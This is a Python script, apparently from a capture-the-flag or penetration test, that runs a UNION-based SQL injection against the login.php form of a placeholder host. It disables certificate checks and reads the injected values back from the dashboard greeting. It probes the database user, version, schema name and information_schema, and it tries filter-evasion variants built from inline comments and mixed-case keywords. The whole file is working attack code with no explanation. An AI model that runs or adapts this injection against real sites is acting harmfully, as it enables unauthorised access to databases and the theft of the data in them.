import urllib.request,urllib.parse,ssl,re,http.cookiejar
U="https://<TARGET_IP>"
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
def probe(expr):
    cj=http.cookiejar.CookieJar()
    op=urllib.request.build_opener(urllib.request.HTTPSHandler(context=ctx),urllib.request.HTTPCookieProcessor(cj))
    user="' UNION SELECT 1,2,(%s),4,5-- -"%expr
    data=urllib.parse.urlencode({"username":user,"password":"x"}).encode()
    try:
        op.open(U+"/login.php",data,timeout=20)
        html=op.open(U+"/dashboard.php",timeout=20).read().decode(errors="replace")
        m=re.search(r"Welcome back,\s*([^<]*)",html); return "OK greeting="+(m.group(1).strip() if m else "?")
    except urllib.error.HTTPError as e: return "HTTP %d"%e.code
    except Exception as e: return "ERR %s"%e
for e in ["5","0x41","(select 5)","user()","@@version","version()","database()",
          "current_user","(SELECT 1 FROM information_schema.tables LIMIT 1)",
          "/*!50000database*/()","dat/**/abase()","(sELeCt database())","substring(user(),1,3)",
          "mid(user(),1,3)","ascii(97)","conv(255,10,16)"]:
    print(repr(e),"->",probe(e))
